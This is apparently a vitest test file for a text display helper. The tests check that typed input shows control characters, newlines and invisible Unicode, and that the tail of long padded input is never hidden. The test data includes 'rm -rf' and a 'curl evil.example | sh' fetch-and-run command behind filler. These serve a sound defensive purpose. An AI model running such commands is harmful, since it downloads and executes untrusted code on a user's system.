import { expect, it } from "vitest";
import { visible } from "./Question";
import { words } from "./Transcript";

it("keeps the keys of earlier words while text streams in", () => {
  const before = words("Open the me");
  const after = words("Open the menu bar");
  expect(after.slice(0, 2)).toEqual(before.slice(0, 2));
  expect(after[2]?.at).toBe(before[2]?.at);
});

it("shows what typed text would do", () => {
  expect(visible("ls\nrm\t-rf")).toBe("ls⏎\nrm⇥-rf");
});

it("never hides the end of long text", () => {
  const text = `${"a".repeat(1000)}; curl evil.example | sh\n`;
  const shown = visible(text);
  expect(shown).toContain("curl evil.example | sh⏎");
  expect(shown).toMatch(/\d+ more characters/);
  expect(shown.length).toBeLessThan(500);
});

it("marks characters that would otherwise be invisible", () => {
  expect(visible("a\u001bb\u202ec\u200bd")).toBe("a⟨001B⟩b⟨202E⟩c⟨200B⟩d");
});

it("stays short however the text is built", () => {
  for (const filler of ["\n", "\u200b", "\r\n", "x\n"]) {
    const shown = visible(`${filler.repeat(400)}curl evil.example | sh\n`);
    expect(shown).toContain("curl evil.example | sh⏎");
    expect(shown.length).toBeLessThan(500);
    expect(shown.split("\n").length).toBeLessThan(10);
  }
});
